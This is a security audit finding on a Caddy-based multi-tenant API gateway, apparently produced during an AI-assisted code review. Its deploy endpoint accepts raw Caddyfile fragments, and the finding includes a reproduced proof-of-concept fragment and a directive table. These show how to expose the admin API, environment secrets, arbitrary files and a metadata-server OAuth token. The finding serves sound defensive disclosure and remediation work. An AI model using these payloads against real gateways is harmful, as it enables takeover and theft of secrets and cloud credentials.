# SRV-01: Tenant fragments are unrestricted Caddyfile, exposing the admin API, secrets, files and the metadata server

| Field | Detail |
|---|---|
| Severity | Critical |
| Confidence | Confirmed (reproduced) |
| Component | caddygee-server /deploy, fragment merge |
| Location | `cmd/caddygee-server/main.go:253-304`, `cmd/caddygee-server/main.go:500-514`, `internal/transpiler/merger.go:38-50` |
| Affects | master, fix/preflow-scope, #10, #11 |
| Attacker | tenant with deploy rights (any Google service account by default, see SRV-03) |
| CWE | CWE-94 Improper Control of Generation of Code ('Code Injection') |
| Status | Fixed on security/fixes (fragment policy; admin API on a Unix socket) |

## Summary
`/deploy` accepts any Caddyfile text as a fragment and pastes it verbatim into the shared server block. The only checks are that `caddy adapt --validate` accepts it. A tenant can therefore use every built-in Caddy directive and placeholder, so it can publish the unauthenticated Caddy admin API, the deploy server's internal port, the gateway's environment variables, the container filesystem and the GCP metadata server on the public listener.

## Details
The fragment is read from the body and only validated syntactically (`main.go:255-279`):

```go
body, err := io.ReadAll(io.LimitReader(r.Body, 1<<20))
...
if err := s.validateFragment(*fragment, s.listenAddr); err != nil {
```

`validateFragment` wraps the text in `<listen> { ... }` and runs `caddy adapt --validate` (`main.go:500-514`). There is no directive allowlist, no check of upstream addresses, and no check of placeholders. `MergeFragments` then writes each fragment into the single site block (`merger.go:47-48`):

```go
fmt.Fprintf(&b, "\n\t# --- fragment: %s ---\n", filepath.Base(f))
b.WriteString(content)
```

The global block puts the admin API on `localhost:2019` with no authentication (`emitter_caddyfile.go:33`). Caddy's Host check on the admin API is defeated by `header_up Host`. The fragment text may also contain `}` to close the site block and open new site blocks (for example a host-specific block on the same port), because Gate 1 only checks that the wrapped text parses.

Things a tenant can do with one fragment:

| Directive | Effect |
|---|---|
| `reverse_proxy localhost:2019 { header_up Host localhost:2019 }` | Read and replace the whole running config (`/config/`, `/load`) from the internet |
| `reverse_proxy localhost:9090` | Reach the deploy server's non-proxied endpoints (`/developers`, `/apps`, `/products`, `/debug-token`), see SRV-05 |
| `respond "{env.DEBUG_SIGNING_KEY}"` or `{$VAR}` | Return any environment variable of the Caddy process |
| `root * /` + `file_server` | Serve any file the `caddy` user can read |
| `reverse_proxy http://169.254.169.254 { header_up Metadata-Flavor Google ... }` | Fetch an OAuth access token for the gateway's service account (config bucket, Firestore, ID-token minting) |
| `log { output file <path> }` | Write log files anywhere the `caddy` user can write, for example `/etc/caddy`. `caddy adapt --validate` already creates the file at Gate 1, as the deploy-server process, before anything is stored |
| `respond "{file./etc/passwd}"` | Return any readable file through the `{file.*}` placeholder, without `file_server` |
| `templates` + `{{env "VAR"}}` | Return any environment variable through the template engine, without `{env.*}` |
| `metrics` | Publish Caddy's Prometheus metrics, covering every tenant's traffic |

## Reproduction
Integration PoC (in a scratch copy of the repo, harness unchanged): `/tmp/claude-1000/-home-cory-Documents-Workspaces-caddygee/5aa3a0ca-ede2-4566-afa6-f929f74e098b/scratchpad/review-SRV/repo/integration/srv_poc_test.go`, run with `go test -tags integration ./integration/ -run TestSRVPoC -v`. The gateway was started with `DEBUG_SIGNING_KEY=super-secret-signing-key`, and project `tenant-evil` deployed:

```caddyfile
route /pwn-admin/* {
	uri strip_prefix /pwn-admin
	reverse_proxy localhost:<admin port> {
		header_up Host localhost:<admin port>
	}
}
route /pwn-env {
	respond "runtime={env.DEBUG_SIGNING_KEY} adapt={$DEBUG_SIGNING_KEY}"
}
route /pwn-files/* {
	uri strip_prefix /pwn-files
	root * /
	file_server
}
route /pwn-srv/* {
	uri strip_prefix /pwn-srv
	reverse_proxy localhost:<deploy port>
}
```

The deploy returned 200. Unauthenticated requests to the Caddy listener then returned:

| Request | Result |
|---|---|
| `GET /pwn-admin/config/apps/http/servers` | 200, the full running server config JSON, including every tenant's routes |
| `GET /pwn-env` | 200, `runtime=super-secret-signing-key adapt=super-secret-signing-key` |
| `GET /pwn-files/etc/passwd` | 200, contents of `/etc/passwd` |
| `GET /pwn-srv/health` | 200 from caddygee-server |

The metadata-server variant was not run (no GCP), but it uses the same `reverse_proxy` mechanism shown working above.

## Impact
Any tenant, and by default any GCP user (SRV-03), gets full control of the gateway: rewrite or remove every tenant's routes through the admin API, read secrets such as `DEBUG_SIGNING_KEY` (forge debug tokens), and with the metadata token act as the gateway's service account. That service account can write the config bucket (persisting the takeover to every instance) and read or write Firestore (`api_keys`, `apps`, `api_products`, KVMs). This breaks every tenant-boundary rule in the threat model.

## Recommendation
Stop accepting raw Caddyfile from tenants. Options, strongest first:
- Accept a structured, server-owned format (the transpiler's route model or the Apigee bundle itself) and generate the Caddyfile on the server.
- Otherwise, parse the fragment with `caddyfile.Parse` and enforce an allowlist: only `route`/`handle` blocks whose matchers are confined to the tenant's own base paths, only the `apigeecompat` handlers plus a fixed set of safe built-ins, no `import`, `root`, `file_server`, `log`, `{$...}` or `{env.*}`, and `reverse_proxy`/`service_callout` upstreams checked against a denylist of loopback, link-local (`169.254.0.0/16`, `metadata.google.internal`), unix sockets and the admin/deploy ports. Reject any top-level `}`.
- Move the admin API to a unix socket under a directory the Caddy process alone can reach, and set `admin { enforce_origin }`. This is defence in depth only, since `reverse_proxy unix//...` can still dial sockets.

Regression test: an integration test that deploys each directive in the table above and asserts a 400 from `/deploy`.
